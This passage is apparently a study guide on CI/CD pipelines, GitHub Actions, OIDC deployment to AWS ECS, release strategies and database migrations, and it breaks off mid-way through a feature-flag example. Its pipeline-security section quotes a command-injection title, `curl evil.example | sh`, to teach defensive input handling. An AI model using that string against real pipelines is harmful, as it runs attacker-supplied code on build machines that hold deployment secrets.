# Day 18 — CI/CD, Release Strategies, Git

> Their SDLC checklist was: Software Development Methodology · Code Review · **Release Strategy** · Code Standards · **Continuous Integration**. You scored 2/4 on SDLC and 2/4 on Git despite the interviewer noting professional experience with both. Same pattern as AWS: real experience, thin articulation.

**What you need before starting.** `week3_infra/01_docker.md` (images, tags, registries) and basic Git (`commit`, `push`, `branch`). The deployment example uses AWS ECS, explained in `week3_infra/02_aws.md`; the two or three facts you need are repeated here.

**How to study it.** Two sittings: §1–§2 (the pipeline), then §3–§5 (releasing, Git, review). For practice on a real repository, drill D3.5 and project P3.2 in `practice/U03_infrastructure.md` build this pipeline and measure it.

---

## 1. CI vs CD vs CD — get the three terms right

### 1.1 The problem: integration day

Three developers work on a payments service. Each one has a branch and works on it for three weeks. Anna renames `Payment.amount` to `amount_minor`. Ben writes a refund feature that uses `payment.amount`. Both branches pass their own tests. On the last day of the month they merge, and nothing works. Nobody knows which of 200 commits is the cause.

The cost of an integration problem grows with the time between writing the code and discovering the problem. After ten minutes the author still remembers the change, and there is one suspect. After three weeks there are hundreds of suspects.

So the solution is to integrate in very small steps, very often, and to let a machine check each step.

### 1.2 The three terms

A **pipeline** is the list of automatic steps between a commit and a running system: check, test, build, deploy. The **trunk** is the main branch that everybody shares, usually called `main`.

| Term | Definition | The test |
|---|---|---|
| **Continuous Integration** | Every developer merges to trunk frequently; every merge is automatically built and tested | Do you find integration problems in minutes or in weeks? |
| **Continuous Delivery** | Every change that passes the pipeline is **deployable**; release is a business decision | Could you deploy right now, with one click? |
| **Continuous Deployment** | Every change that passes automatically **goes to production** | No human in the loop at all |

```text
commit ──▶ build + test ──▶ deploy to staging ──▶ [ person approves ] ──▶ production
└── Continuous Integration ┘
└────────────── Continuous Delivery ──────────────────────────────────────┘
                                                   (remove the approval and it
                                                    is Continuous Deployment)
```

**Staging** is a copy of production, with the same kind of infrastructure but no real customers.

> **The distinction people fumble:** Delivery means *ready* to deploy; Deployment means *actually* deployed. Getting this right in one sentence is free credit.

Which one should a company choose? Continuous deployment needs strong automated tests, good monitoring and a fast way back. A regulated payment company may require that a second person approves each production change. That is still continuous delivery, as long as the approval is the only manual step.

### 1.3 CI is a practice, not a tool

**You can have Jenkins and no CI.** Jenkins, GitHub Actions and GitLab CI are programs that run pipelines. If branches live for three weeks, you are not continuously integrating anything. You are running tests on code that is three weeks behind everybody else's.

What the practice asks for:

1. Everybody merges to trunk at least about once a day, in small changes.
2. Every change is built and tested automatically.
3. When trunk is broken, repairing it comes before new work, because everybody builds on it.
4. The pipeline is fast. If it takes 45 minutes, people collect changes into bigger ones, and the integration problem returns. Ten minutes is a common target.

How do you merge a feature that needs three weeks? In small, unfinished parts that are hidden from users. That is what feature flags are for (§3.7).

### 1.4 How do you know whether you are good at it? DORA metrics

"We deploy often" is an opinion. **DORA** (DevOps Research and Assessment, a research program now run by Google Cloud) defined a small set of measurements for software delivery. The current model has five:

| Metric | Question | How to measure it |
|---|---|---|
| **Change lead time** | How long from commit to production? | Deployment time minus commit time |
| **Deployment frequency** | How often do we deploy? | Count production deployments per week |
| **Failed deployment recovery time** | How long until a bad deployment is repaired? | From the failed deployment to the rollback or fix |
| **Change fail rate** | How many deployments need immediate intervention? | Failed deployments ÷ all deployments |
| **Deployment rework rate** | How many deployments are unplanned repairs? | Unplanned fix deployments ÷ all deployments |

DORA groups the first three as *throughput* and the last two as *instability*. Many articles still show the older model with four metrics; there, recovery time was called "time to restore service" or MTTR and belonged to stability.

A small calculation. In one month a team deploys 40 times. Two deployments break something and are rolled back, one after 10 minutes and one after 50. Three deployments are urgent, unplanned fixes. The change fail rate is 2 ÷ 40 = 5 %. The rework rate is 3 ÷ 40 = 7.5 %. The average recovery time is 30 minutes.

The main research result is that **speed and stability are not opposites**: the best teams are good at all five. The common cause is small changes. A small change is easy to review, easy to test, and easy to undo.

⚠️ Use the numbers to improve one service over time. If they become a target for ranking teams, people split deployments to raise the count and stop reporting failures.

### 1.5 The section in one minute

Continuous integration: everybody merges small changes to trunk often, and each one is built and tested. Continuous delivery: every change that passes *could* go to production; a person decides when. Continuous deployment: it *does* go, with no person involved. CI is a habit; a CI server with three-week branches is not CI. DORA measures the result with five numbers: change lead time, deployment frequency, failed deployment recovery time, change fail rate, deployment rework rate. Small changes improve all of them.

---

## 2. A real pipeline

### 2.1 The vocabulary of GitHub Actions

GitHub Actions runs pipelines described in YAML files inside the repository, in `.github/workflows/`. The pipeline is therefore versioned and reviewed like code. GitLab CI, CircleCI and others have the same concepts under slightly different names.

- An **event** starts the pipeline: a push, a pull request, a schedule, a button.
- A **workflow** is one YAML file.
- A workflow contains **jobs**. Each job gets its own fresh virtual machine, called a **runner**. Jobs run in parallel unless one declares that it `needs` another.
- A job contains **steps**, executed in order on the same machine. A step is either a shell command (`run:`) or an **action** (`uses:`), which is a reusable step published in another repository.

Two consequences explain most beginner problems:

1. **Jobs share nothing.** A file created in job `test` does not exist in job `build`. You pass data through a registry, a cache or an artifact (§2.5).
2. **A step fails if its command exits with a status other than 0.** The job then stops and is red, and jobs that need it are skipped. This is the whole mechanism behind "the tests block the deployment".

### 2.2 The complete workflow

The example builds and deploys the `payments-api` of `week3_infra/01_docker.md` §3, now with a PostgreSQL database and tests. Read it once quickly; the next subsections explain each part.

```yaml
# .github/workflows/ci.yml
name: CI
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: ci-${{ github.event.pull_request.number || github.run_id }}
  cancel-in-progress: true

env:
  IMAGE: ghcr.io/${{ github.repository }}

jobs:
  quality:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@36300bab3f61b84e19f32b6bd26b7897f3c7e951 # v10.4.2
        with:
          python-version: "3.14"
      - run: uv sync --locked
      - run: uv run ruff check .
      - run: uv run ruff format --check .
      - run: uv run mypy app/
      - run: uv run bandit -r app/
      - run: uv run pip-audit

  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    strategy:
      fail-fast: false
      matrix:
        python-version: ["3.14", "3.15"]
    services:
      postgres:
        image: postgres:18
        env:
          POSTGRES_PASSWORD: test
        ports: ["5432:5432"]
        options: >-
          --health-cmd pg_isready
          --health-interval 5s
          --health-timeout 3s
          --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:test@localhost:5432/postgres
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@36300bab3f61b84e19f32b6bd26b7897f3c7e951 # v10.4.2
        with:
          python-version: ${{ matrix.python-version }}
      - run: uv sync --locked
      - run: uv run alembic upgrade head
      - run: uv run pytest --cov=app --cov-fail-under=80 --junitxml=report.xml
      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: test-report-${{ matrix.python-version }}
          path: report.xml
          retention-days: 14

  build:
    needs: [quality, test]
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    timeout-minutes: 20
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v7
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - uses: docker/setup-buildx-action@v4
      - uses: docker/build-push-action@v7
        with:
          push: true
          tags: ${{ env.IMAGE }}:${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max
      - uses: aquasecurity/trivy-action@ed142fd0673e97e23eac54620cfb913e5ce36c25 # v0.36.0
        with:
          image-ref: ${{ env.IMAGE }}:${{ github.sha }}
          exit-code: "1"
          severity: HIGH,CRITICAL
          ignore-unfixed: true

  deploy-staging:
    needs: build
    runs-on: ubuntu-latest
    environment: staging
    concurrency:
      group: deploy-staging
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::111111111111:role/deploy-staging
          aws-region: eu-central-2
      - run: ./deploy.sh staging "$GITHUB_SHA"

  deploy-prod:
    needs: deploy-staging
    runs-on: ubuntu-latest
    environment: production
    concurrency:
      group: deploy-production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::222222222222:role/deploy-prod
          aws-region: eu-central-2
      - run: ./deploy.sh production "$GITHUB_SHA"
```

```text
pull request:   quality ─┐
                test ×2 ─┴─▶ result shown on the pull request; nothing is deployed

push to main:   quality ─┐
                test ×2 ─┴─▶ build ─▶ deploy-staging ─▶ (approval) ─▶ deploy-prod
```

The versions are the current major versions in December 2026. They change about once a year. Look at the *Releases* page of each action when you copy this.

### 2.3 The header: trigger, permissions, concurrency

- **`on:`** The workflow runs for each update of a pull request and for each push to `main`. A merged pull request is a push to `main`, so the code is tested twice. That is intended: for a pull request GitHub tests a temporary merge of your branch with `main`, but `main` can move before you click the button.
- **`permissions: contents: read`** Every run gets an automatic token, `GITHUB_TOKEN`, to talk to the GitHub API. This line reduces it to reading the code. Jobs that need more ask for it themselves. If an action or a dependency is malicious, it can do less damage.
- **`${{ … }}`** is an expression. GitHub replaces it before the step runs. `github.sha` is the commit hash, `github.repository` is `owner/name`. (Image names must be lowercase. If your GitHub name has capital letters, write the image name by hand.)
- **`concurrency`** At most one run per `group` is active. For a pull request the group is its number, so when you push again, `cancel-in-progress` stops the run of the old commit and saves minutes. For a push to `main` there is no pull request number, and `||` falls back to `github.run_id`, which is unique. So runs on `main` are **never cancelled**. This matters: with `group: ci-${{ github.ref }}`, a second merge would kill the first run in the middle of a deployment.
- The deploy jobs have their own group without `cancel-in-progress`. Two deployments to the same environment never overlap; the second one waits. GitHub keeps one waiting job per group by default and replaces it with a newer one. For deployments that is what you want: the newest version wins.
- **`timeout-minutes`** stops a hanging job. The default is 360 minutes, and in a private repository you pay for them.

### 2.4 `quality` and `test`: cheapest first

**`actions/checkout`** clones the repository onto the runner. The machine is empty before this step. **`setup-uv`** installs `uv` and stores its download cache between runs. The cache key contains a hash of `uv.lock`: if the lock file changes, the key changes, and an old cache can't be used for new dependencies.

`uv sync --locked` installs exactly the versions in `uv.lock`, and fails if the lock file does not match `pyproject.toml`. The check tools in the table below are development dependencies of the project, so they are locked too. Without a lock file, a new release of some library can make the pipeline red without any change on your side.

| Command | What it finds | Type of tool |
|---|---|---|
| `ruff check .` | Unused imports, undefined names, common bugs | Linter |
| `ruff format --check .` | Files not formatted; `--check` reports and changes nothing | Formatter |
| `mypy app/` | `str` passed where `int` is expected | Type checker |
| `bandit -r app/` | Dangerous code: SQL built from strings, weak hashes, `shell=True` | **SAST**, static application security testing: reads the code without running it |
| `pip-audit` | Installed packages with a published vulnerability | Dependency scanner. A published vulnerability has a **CVE** number (Common Vulnerabilities and Exposures) |

**The matrix.** `strategy.matrix` creates one copy of the job for each value, in parallel. Here the tests run on Python 3.14 and 3.15. For a service that runs on one version, one entry is enough; the second is useful to prepare an upgrade. `fail-fast: false` lets the other copies finish when one fails, so you see whether the failure is specific to one version.

**The service container.** `services.postgres` starts a real PostgreSQL next to the job. `pg_isready` is a small program in the image that asks whether the server accepts connections. GitHub waits until this health check passes before it runs the first step. Use the same major version as in production.

Why not one shared test database? Because two pipelines would then change the same tables at the same time, and tests would fail for reasons unrelated to the code. An **ephemeral** database, which exists only for this job, is always clean.

`alembic upgrade head` applies all database migrations (Alembic is the migration tool for SQLAlchemy). It proves that the migrations work on an empty database. It does not prove that they are safe on a big one (§3.6).

`--cov-fail-under=80` fails if the tests execute less than 80 % of the lines.

**Why separate jobs?** Lint takes seconds, tests take minutes. In parallel you wait only for the slower one. The general rule is **fail fast, cheapest first**: do not spend 15 minutes on integration tests for code with a syntax error.

### 2.5 Artifacts and caches are different things

An **artifact** is a file that a run produces and you want to keep: a test report, a compiled package. `upload-artifact` stores it with the run, and you can download it from the web page or in another job. `if: ${{ !cancelled() }}` runs the step also after failed tests, which is exactly when you need the report.

A **cache** is only for speed. It can disappear at any time, and the pipeline must still give the same result without it.

| | Artifact | Cache |
|---|---|---|
| **Purpose** | A result | Save time |
| **If it is missing** | Something is wrong | The run is slower |
| **Key** | A name, per run | Usually a hash of the lock file |

The most important artifact here is not a file but the **container image**. It goes to a registry, here GitHub's `ghcr.io`. (Teams on AWS often use Amazon's registry ECR instead, because ECS can pull from it with its IAM role. For a private image on `ghcr.io`, ECS needs a stored token.)

### 2.6 `build`: one image, tagged by commit

`needs: [quality, test]` waits for both. `if: github.event_name == 'push'` restricts the job to `main`. The price is that a broken Dockerfile is discovered after the merge; if yours changes often, add a build without `push` to the pull request.

- `docker/login-action` runs `docker login` with the automatic token. `packages: write` allows that token to upload images.
- `setup-buildx-action` prepares BuildKit, Docker's build engine, so that it can use an external cache.
- `cache-from` / `cache-to: type=gha` stores image layers in the GitHub cache. A fresh runner has no layers, so without this each build starts from zero. `mode=max` also stores the layers of intermediate stages.
- **Trivy** looks inside the finished image for packages with known vulnerabilities, including Debian packages that `pip-audit` can't see. `exit-code: "1"` makes a finding fail the job. `ignore-unfixed` skips problems for which no fix exists, because nobody can act on them.

**Why tag with the commit SHA and never deploy `latest`?** A tag is a movable name. Suppose production runs `latest` and has a bug. Which code is that? You can't tell. You want to go back; to what? The previous image has lost its name. And if a machine restarts during the night, it may pull a newer `latest`, so you get a deployment that nobody started. With `payments-api:3f2a9c1…` the name says which commit it is, and a rollback means deploying the previous name. (The strictest form is the image *digest*, a hash of the content, which can't be moved at all: `week3_infra/01_docker.md` §2.)

**Why build only once?** `deploy-staging` and `deploy-prod` use the *same* image. Suppose you build again for production. Between the two builds the base image received an update. Production now runs something that nobody tested. So the artifact is **promoted** through the environments, and only the configuration differs (environment variables, secrets).

### 2.7 Environments and the approval

`environment: production` connects the job to an *environment* configured in the repository settings. It adds three things:

1. **Protection rules.** With *required reviewers*, the job waits until one of the named people clicks "Approve". This is the manual gate of continuous delivery. A second rule limits the environment to certain branches; set it to `main`, so that a workflow on another branch can't use it.
2. **Its own secrets and variables.** A pull request job can't read the production secrets.
3. **A history** of what was deployed when.

⚠️ For private repositories, required reviewers need the GitHub Enterprise plan. Public repositories have them for free.

### 2.8 OIDC: deploying without a stored key

**The problem.** The job must call AWS. The old way: create an AWS access key and save it as a repository secret. This key works from any computer in the world until somebody deletes it. If one malicious action prints it, the attacker has your deployment rights.

**The idea.** AWS can't know a virtual machine that was born one minute ago. But GitHub knows precisely what it is: which repository, which branch, which environment. So GitHub signs a statement, and AWS checks the signature. The standard for this is **OpenID Connect (OIDC)**, the same one that powers "Log in with Google".

```text
 job on a runner              GitHub OIDC provider              AWS STS
      │ 1. "who am I?"  ─────────────▶│                            │
      │◀── 2. signed token (JWT) ─────│                            │
      │      sub = repo:acme/payments-api:environment:production   │
      │                                                            │
      │ 3. "I want role deploy-prod", plus the token ─────────────▶│
      │                    4. signature valid? aud and sub allowed?│
      │◀── 5. temporary credentials (1 hour by default) ───────────│
```

- `id-token: write` is the permission for step 1. It gives no write access to anything else.
- A **JWT** (JSON Web Token) is a signed JSON document. Its fields are called *claims*. `sub` (subject) says who it is about, `aud` (audience) for whom it was made.
- **STS** (Security Token Service) is the AWS service that hands out temporary credentials.
- `configure-aws-credentials` does steps 1 to 5 and puts the credentials into environment variables for the next steps.

Before this works, someone registers GitHub as an identity provider in AWS once, and gives the role a **trust policy**, the document that says who may assume it:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {
      "Federated": "arn:aws:iam::222222222222:oidc-provider/token.actions.githubusercontent.com"
    },
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringEquals": {
        "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
        "token.actions.githubusercontent.com:sub": "repo:acme/payments-api:environment:production"
      }
    }
  }]
}
```

The `sub` condition is the important line. Without it, *any* repository on GitHub could ask for this role. With it, only a job of this repository in the environment `production` can, and that environment requires the approval.

⚠️ The format of `sub` changed in 2026. Repositories created, renamed or transferred after 15 July 2026 include numeric IDs: `repo:acme@123456/payments-api@456789:environment:production`. The IDs prevent an attack: if you delete your account and someone registers the same name, that person must not inherit your access. If AWS answers `Not authorized to perform sts:AssumeRoleWithWebIdentity`, compare this string first.

`eu-central-2` is the AWS region Zurich, for data that has to stay in Switzerland.

### 2.9 What `deploy.sh` does

"Deploy" is often hidden behind a script name. Here is a complete one. Three ECS facts: a **task definition** is the versioned description of your container (image, CPU, memory); a **service** keeps N copies of it running behind the load balancer; a **cluster** is a group of services.

```bash
#!/usr/bin/env bash
# Usage: ./deploy.sh <environment> <git-sha>
set -euo pipefail

environment="$1"
sha="$2"
image="ghcr.io/acme/payments-api:${sha}"
cluster="payments-${environment}"
service="api"
taskdef="$(mktemp)"

# 1. Copy the current task definition, changing only the image.
current="$(aws ecs describe-services --cluster "$cluster" --services "$service" \
  --query 'services[0].taskDefinition' --output text)"
echo "running now: $current"
aws ecs describe-task-definition --task-definition "$current" --query taskDefinition \
  | jq --arg image "$image" '
      .containerDefinitions[0].image = $image
      | del(.taskDefinitionArn, .revision, .status, .requiresAttributes,
            .compatibilities, .registeredAt, .registeredBy)' > "$taskdef"
new="$(aws ecs register-task-definition --cli-input-json "file://$taskdef" \
  --query taskDefinition.taskDefinitionArn --output text)"
echo "deploying:   $new"

# 2. Run the database migration once, before any new instance starts.
network="$(aws ecs describe-services --cluster "$cluster" --services "$service" \
  --query 'services[0].networkConfiguration' --output json)"
task="$(aws ecs run-task --cluster "$cluster" --task-definition "$new" --launch-type FARGATE \
  --network-configuration "$network" \
  --overrides '{"containerOverrides":[{"name":"api","command":["alembic","upgrade","head"]}]}' \
  --query 'tasks[0].taskArn' --output text)"
aws ecs wait tasks-stopped --cluster "$cluster" --tasks "$task"
exit_code="$(aws ecs describe-tasks --cluster "$cluster" --tasks "$task" \
  --query 'tasks[0].containers[0].exitCode' --output text)"
if [[ "$exit_code" != "0" ]]; then
  echo "migration failed with exit code $exit_code; nothing was deployed" >&2
  exit 1
fi

# 3. Start the rolling update and wait for the result.
aws ecs update-service --cluster "$cluster" --service "$service" --task-definition "$new" > /dev/null
aws ecs wait services-stable --cluster "$cluster" --services "$service"

# 4. Did the new version win, or did ECS roll back?
final="$(aws ecs describe-services --cluster "$cluster" --services "$service" \
  --query 'services[0].taskDefinition' --output text)"
if [[ "$final" != "$new" ]]; then
  echo "rolled back to $final" >&2
  exit 1
fi
echo "deployed $sha to $environment"
```

Read it in four steps:

- `set -euo pipefail` stops the script at the first error (`week3_infra/05_unix.md` §4). In a deployment script this is essential.
- **Step 1.** `--query` selects one field of the JSON answer. `jq` is a command-line program that transforms JSON; this expression replaces the image and deletes the fields that AWS itself added (number, status, date), because `register-task-definition` rejects them. The result is a new version of the description. Nothing runs yet.
- **Step 2.** `run-task` starts one container of the new image with a different command, the migration. It runs **once**, not in every instance at startup, because four instances starting together would run it four times at the same moment. If it fails, the old version is still serving and nothing else happened.
- **Step 3.** `update-service` starts a rolling update (§3.2). `wait services-stable` asks every 15 seconds until the update has finished, and gives up with an error after 10 minutes.
- **Step 4.** With the ECS *deployment circuit breaker* switched on, ECS itself returns to the old version when new instances don't become healthy. Then the service is "stable" too, but with the old code. Without this check the pipeline would be green although the deployment failed.

A run against a fake `aws` command, once successful and once with a failing migration, prints:

```text
running now: arn:td/payments-api:41
deploying:   arn:td/payments-api:42
deployed 3f2a9c1 to production

running now: arn:td/payments-api:41
deploying:   arn:td/payments-api:42
migration failed with exit code 1; nothing was deployed
```

On Kubernetes the equivalent of steps 1, 3 and 4 is `kubectl set image` followed by `kubectl rollout status`. In **GitOps** the pipeline doesn't touch the cluster at all: it commits the new image tag to a Git repository, and a program inside the cluster applies it (`week3_infra/07_kubernetes.md` §6).

### 2.10 The pipeline is a target

The pipeline can deploy to production, so whoever controls it controls production. Moving security checks from the end of a project to the pipeline is called **shifting left**: earlier on the timeline. But the pipeline itself needs protection as well.

- **Pin third-party actions to a full commit SHA.** `uses: someone/action@v1` means "whatever `v1` points to today", and the owner, or a thief with the owner's password, can move it. This happened in March 2026: attackers moved almost all version tags of `aquasecurity/trivy-action` to malicious code that collected the secrets of every pipeline that ran it. Ironically it was a security scanner. A pipeline that had pinned the action to an earlier SHA kept running the original code. That is why Trivy and `setup-uv` are pinned above, with the version in a comment; a bot such as Dependabot keeps both up to date. A strict team pins the actions of GitHub, Docker and AWS too, or uses the workflow lockfile (`tooling/12_git_github_actions.md` §3.8).
- **Never run untrusted code with secrets.** `pull_request` from a fork runs without secrets. `pull_request_target` runs *with* them, and is dangerous if the job then checks out the fork's code (`tooling/12_git_github_actions.md` §3).
- **Don't put `${{ github.event.pull_request.title }}` into a `run:` line.** The text is inserted before the shell sees it, so a title like `"; curl evil.example | sh` becomes a command. Pass it through `env:` and use `"$TITLE"`.
- **Secrets are masked in logs** (`***`), but only if they appear exactly as stored. A Base64-encoded secret is not masked.

### 2.11 When the pipeline is slow or unreliable

A **flaky** test fails sometimes without a code change. It is worse than a missing test: people learn to click "re-run", and then they also re-run real failures. Find the cause (usually time, order, or shared state; see `week4_architecture/03_testing.md` §6), or move the test out of the blocking set with a ticket and a date.

For speed, measure first: the run page shows the duration of each step. Typical improvements, in this order: cache dependencies, run jobs in parallel, run tests in parallel (`pytest -n auto` from the plugin `pytest-xdist` uses one process per CPU core), run slow end-to-end tests only on `main`.

In a busy repository two pull requests can each be green and break `main` together, like Anna's and Ben's. A **merge queue** solves this: it tests each change on top of the ones ahead of it, and merges only if that passes.

### 2.12 The section in one minute

- **Fail fast, cheapest first.** Lint (seconds) before tests (minutes) before integration (tens of minutes).
- **Tag images by commit SHA, never deploy `latest`.** `latest` makes deployments non-reproducible and rollback ambiguous.
- **The same artifact promotes through environments.** Never rebuild between staging and production; you'd be deploying something you didn't test.
- **Security in the pipeline:** SAST (bandit), dependency scanning (pip-audit), container scanning (Trivy), actions pinned to a SHA.
- **Cache aggressively,** with the lock file's hash in the key, so that caches are invalidated correctly.
- **Ephemeral test dependencies as services,** not a shared staging database.
- **No long-lived cloud keys: OIDC.** GitHub signs a short-lived token that says "repo X, environment production". AWS trusts GitHub's identity provider and lets only that subject assume the deploy role. Nothing to leak, nothing to rotate.
- **`concurrency`** cancels superseded pull request runs, but must not cancel a deployment. **`matrix`** runs a job over several versions in parallel. **Environments** add approvals and their own secrets.

---

## 3. Release strategies — explicitly on their checklist

### 3.1 The problem: replacing a running system

Four instances of version 1 (v1) are serving customers behind a load balancer, the component that distributes requests among them. You want version 2 (v2). The simplest method is to stop v1 and start v2:

```text
time ──▶        v1 v1 v1 v1 │ - - - - - - - │ v2 v2 v2 v2
customers:          ok      │  502 errors   │     ok (if v2 works)
```

This is called **recreate**. It has two weaknesses. There is **downtime** while v2 starts. And if v2 has a bug, **all** customers meet it at once, and the way back costs the same downtime again.

Every other strategy tries to improve one of three things: downtime, **blast radius** (how many customers a bad version hurts), and the time to go back.

### 3.2 Rolling: replace instances in batches

```text
start      [v1] [v1] [v1] [v1]          100 % v1
step 1     [v1] [v1] [v1] [v1] [v2]     v2 starts; no traffic until its health check passes
step 2     [v1] [v1] [v1] [v2]          one v1 finishes its requests and stops
step 3     [v1] [v1] [v2] [v2]          …
end        [v2] [v2] [v2] [v2]          100 % v2
```

This is the default of ECS and Kubernetes. It needs almost no additional machines. For each instance the order is: start v2, wait until its health check passes, send traffic to it, stop sending traffic to one v1, let that v1 finish its requests, stop it. The last part is **connection draining**, and it only works if your application reacts to SIGTERM (`week3_infra/01_docker.md` §3).

Two consequences:

- **Both versions serve customers at the same time** for minutes. A customer can load a page from v2 and send the form to v1.
- A health check says "the process answers", not "the refund calculation is right". A logical bug passes the check and reaches 100 % of the customers.

Going back means another rolling update with the old image. It takes as long as the first one.

### 3.3 Blue/green: two environments and a switch

```text
before               load balancer ──▶ BLUE  (v1, 4 instances)
                                       GREEN (v2, 4 instances)  ◀── you test here
switch               load balancer ──▶ GREEN (v2)
                                       BLUE  (v1, still running, no traffic)
problem? switch back load balancer ──▶ BLUE  (v1)
```

You start v2 completely next to v1, test it with real infrastructure, and then change one setting in the load balancer. New requests go to green. Blue stays for an hour, or a day, as insurance. Going back is the same setting again, which takes seconds.

The price is double capacity during that time. With containers this may be one hour of extra instances, not a second data centre.

Two details that interviewers ask about:

- **Switch at the load balancer, not in DNS.** Clients cache DNS answers, so some would stay on blue for minutes or hours (`week3_infra/06_networks.md` §6).
- **Both colours use one database.** The switch back is only safe if v1 can work with everything that v2 has written. This is the hard part, and §3.6 is about it.

### 3.4 Canary: a small percentage first

Miners took canaries into the mine; the bird reacted to gas before the people did. In a **canary release** a small share of real traffic goes to v2, and you compare its metrics with those of v1.

```text
10:00   v1 ████████████████████ 99 %    v2 ▏ 1 %      watch 15 min: errors, latency, payments/min
10:15   v1 ███████████████████  95 %    v2 █ 5 %      watch
10:30   v1 ███████████████      75 %    v2 █████ 25 % watch
11:00                                   v2 ████████████████████ 100 %
        any step: v2 worse than v1  ──▶  v2 back to 0 %
```

If v2 is broken, 1 % of the customers see it for 15 minutes, instead of all of them.

**A canary needs enough traffic.** Suppose the API receives 100 requests per second, and 0.5 % of them fail normally. With 1 % of the traffic, v2 gets 1 request per second, so 300 in five minutes. You expect 300 × 0.005 = 1.5 errors. You see 4. Is v2 bad? By pure chance a healthy version shows 4 or more errors in about 7 % of such windows, so you can't be sure. With 10 % of the traffic you get 3,000 requests; a healthy version gives about 15 errors, and a version that fails 2 % of the time gives about 60. Now the difference is clear. So for a small service, choose a bigger share or wait longer.

**Compare with v1 at the same moment,** not with yesterday. If a bank is down, both versions show errors, and the canary is not guilty.

**Automate the decision.** Tools such as Argo Rollouts (for Kubernetes) or the canary deployments of AWS CodeDeploy and ECS move the percentages and go back when an alarm fires. A person who watches a graph gets tired.

### 3.5 Shadow traffic, and the comparison

In a **shadow** (or mirror) deployment, each real request is copied. v1 answers the customer. v2 gets the copy, and its answer is thrown away or compared.

```text
request ──▶ proxy ──▶ v1 ──▶ answer to the customer
              └─ copy ▶ v2 ──▶ answer compared and discarded
```

It is a good test for a rewritten calculation under real load, with no risk for the answers. ⚠️ The danger is side effects: if v2 really charges the card or sends the email, the customer is charged twice. The copy must use fake versions of external services and its own database.

| Strategy | Mechanism | Rollback | Cost |
|---|---|---|---|
| **Recreate** | Stop old, start new | Redeploy old | Downtime |
| **Rolling** | Replace instances in batches | Another rolling update, minutes | **Two versions run simultaneously** |
| **Blue/Green** | Two full environments; flip the load balancer | **Flip back, seconds** | 2× capacity during the release |
| **Canary** | Route 1 % → 5 % → 25 % → 100 %, watching metrics | Shift traffic back, seconds | Needs traffic and good metrics |
| **Feature flags** | Deploy hidden, enable per user or segment | Switch off, seconds | Flag debt if not cleaned up |
| **Shadow/mirror** | Duplicate real traffic to the new version, discard responses | Not needed: it never serves users | Complex; side effects must be blocked |

When is *recreate* right? When two versions must not run together (a worker that must exist only once), or when nobody is working at that time.

### 3.6 The database: why "just roll back" fails

An application can go back to yesterday's version. Data can't. Look at one release that renames a column together with the code:

```text
10:00  migration: ALTER TABLE payments RENAME COLUMN amount TO amount_minor
10:00  v1 is still serving:  SELECT amount FROM payments
       ERROR:  column "amount" does not exist          ← failures during the rollout
10:05  v2 everywhere, but v2 has a bug. Roll back to v1?
       ERROR:  column "amount" does not exist          ← no way back
```

In a rolling, blue/green or canary release, both versions use one database at the same time. So the rule is **backward compatibility: every schema must work with the version before and the version after.**

The pattern that achieves this is **expand–contract**. First *expand* the schema with something new that the old code ignores. Move the code. Then *contract*: remove what nobody uses any more.

| Deployment | Database | Code | Can you go back? |
|---|---|---|---|
| 1 | Add a nullable column `amount_minor` | Unchanged; ignores it | Yes |
| 2 | — | Writes both columns, reads `amount` | Yes |
| 3 | Backfill: fill the new column for old rows, in batches | Unchanged | Yes |
| 4 | — | Reads `amount_minor`, still writes both | Yes: `amount` is still correct |
| 5 | Allow NULL in `amount` | Uses only `amount_minor` | Only after copying data back |
| 6 | Drop `amount` | Unchanged | No |

It looks slow. But no customer notices anything, and until step 4 each step can be undone. Days can pass between the steps. The SQL, with the locks and the batches, is in `week1_databases/06_scaling.md` §7.

Three rules for migrations in a pipeline:

1. **Migrate before the new code starts, in a separate step, once.** That is step 2 of `deploy.sh`. The exception is *contract*: a column is dropped only after the last version that reads it is gone, so it belongs to a later release.
2. **Avoid long locks.** On PostgreSQL, `CREATE INDEX` without `CONCURRENTLY` blocks writes to the table until it finishes. In the empty CI database that takes a millisecond, and in production minutes. Set `lock_timeout`, so that a migration gives up instead of blocking everybody.
3. **Repair forward.** Don't count on "down" migrations in production. A down migration can recreate a dropped column, but not its data.

The same rule holds for APIs and messages. If v2 publishes an event with a new required field, a v1 consumer must tolerate it. Add fields, don't rename them, and ignore fields that you don't know.

**Roll back or roll forward?** Rolling *back* means deploying the previous version. Rolling *forward* means repairing the bug and deploying again. During an incident, roll back first if you can: you know that the old version worked, and it needs no thinking. Then find the cause calmly. Roll forward when going back is impossible, for example after a contract step.

### 3.7 Feature flags: separate deploy from release

**Deploy** means that the code runs in production. **Release** means that customers use it. Without flags, both happen in the same second. A **feature flag** is a condition in the code whose value can be changed at run time:

```text
if is_enabled("new-checkout", user_id): new path
else:                                   old path
```

You deploy on Tuesday with the flag off; nothing changes for anyone. On Wednesday you switch it on for employees, on Thursday for 1 %, next week for everybody. If something goes wrong, you switch it off in seconds, without a deployment.

How do you select "1 % of the users" so that a user doesn't see the new page now and the old one after a click? Not with a random number per request. Calculate a stable number from the user ID:

```python
import hashlib


def bucket(flag: str, user_id: str) -> int:
    """A stable number from 0 to 99 for this user and this flag."""
    digest = hashlib.sha256(f"{flag}:{user_id}".encode()).digest()
    return int.from_bytes(digest[:8], "big") % 100


